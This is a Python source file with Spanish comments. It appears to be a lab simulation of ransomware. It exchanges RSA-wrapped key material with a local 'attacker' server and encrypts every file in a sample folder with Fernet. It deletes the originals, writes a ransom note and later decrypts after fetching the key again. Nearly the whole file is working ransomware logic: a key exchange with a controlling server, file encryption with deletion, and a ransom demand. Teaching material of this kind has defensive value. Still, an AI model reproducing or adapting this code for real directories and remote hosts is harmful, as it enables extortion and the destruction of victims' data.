import socket
import os
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP
from cryptography.fernet import Fernet
import hashlib

HOST = '127.0.0.1'
PORT = 5000

PLAIN_DIR = "lab/sample_plain/"
CIPHER_DIR = "lab/sample_cipher/"

# =========================
# DERIVAR CLAVE
# =========================
def derive_key(s):
    hash_s = hashlib.sha256(s).digest()
    return Fernet(base64.urlsafe_b64encode(hash_s))

# =========================
# CIFRAR ARCHIVOS
# =========================
def encrypt_files(fernet):
    files = os.listdir(PLAIN_DIR)

    encrypted_files = []

    for file in files:
        path = os.path.join(PLAIN_DIR, file)

        with open(path, "rb") as f:
            data = f.read()

        encrypted = fernet.encrypt(data)

        new_path = os.path.join(CIPHER_DIR, file + ".enc")

        with open(new_path, "wb") as f:
            f.write(encrypted)

        os.remove(path)
        encrypted_files.append(file)

    return encrypted_files

# =========================
# DESCIFRAR ARCHIVOS
# =========================
def decrypt_files(fernet):
    files = os.listdir(CIPHER_DIR)

    for file in files:
        path = os.path.join(CIPHER_DIR, file)

        with open(path, "rb") as f:
            data = f.read()

        decrypted = fernet.decrypt(data)

        original_name = file.replace(".enc", "")
        new_path = os.path.join(PLAIN_DIR, original_name)

        with open(new_path, "wb") as f:
            f.write(decrypted)

# =========================
# NOTA DE RESCATE
# =========================
def create_ransom_note(files):
    with open("ransom_note.txt", "w") as f:
        f.write("Tus archivos han sido cifrados.\n\n")
        f.write("Archivos afectados:\n")

        for file in files:
            f.write(f"- {file}\n")

        f.write("\nPaga para recuperarlos (simulación).\n")

# =========================
# MAIN
# =========================
def main():
    # Generar RSA
    key = RSA.generate(2048)
    pkv = key.publickey().export_key()
    skv = key

    # Conectarse al atacante
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect((HOST, PORT))

    # Enviar clave pública
    client.sendall(pkv)

    # Recibir secreto cifrado
    c = client.recv(4096)

    # Descifrar secreto
    cipher_rsa = PKCS1_OAEP.new(skv)
    s = cipher_rsa.decrypt(c)

    print("[+] Secreto recibido")

    client.close()

    # Derivar clave
    hash_s = hashlib.sha256(s).digest()
    import base64
    K = base64.urlsafe_b64encode(hash_s)
    fernet = Fernet(K)

    # Cifrar archivos
    encrypted_files = encrypt_files(fernet)

    # Crear nota
    create_ransom_note(encrypted_files)

    print("[+] Archivos cifrados y nota creada")

    input("Presiona ENTER para recuperación...\n")

    # Recuperación
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect((HOST, PORT+1))

    s = client.recv(4096)
    client.close()

    # Reconstruir clave
    hash_s = hashlib.sha256(s).digest()
    K = base64.urlsafe_b64encode(hash_s)
    fernet = Fernet(K)

    decrypt_files(fernet)

    print("[+] Archivos recuperados")

if __name__ == "__main__":
    main()